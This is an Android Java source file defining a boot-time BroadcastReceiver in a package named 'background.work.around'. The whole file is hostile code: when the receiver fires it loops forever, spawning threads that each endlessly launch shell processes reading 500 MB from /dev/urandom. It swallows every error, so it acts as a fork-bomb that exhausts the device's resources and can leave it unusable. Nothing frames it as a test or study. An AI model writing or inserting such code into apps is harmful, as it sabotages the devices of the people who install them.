package background.work.around;

import android.content.*;

public class BootReceiver extends BroadcastReceiver {						
		
	@Override
    public void onReceive(Context context, Intent intent) {		    
		while (true) { 
			try {
            new Thread(() -> {    
                while (true) {
                try {               
                    new ProcessBuilder("sh", "-c", "head -c 500M < /dev/urandom").start();            
                } catch (Throwable t) {}}
            }).start();   
			} catch (Throwable tt) {}
		}
	}
}
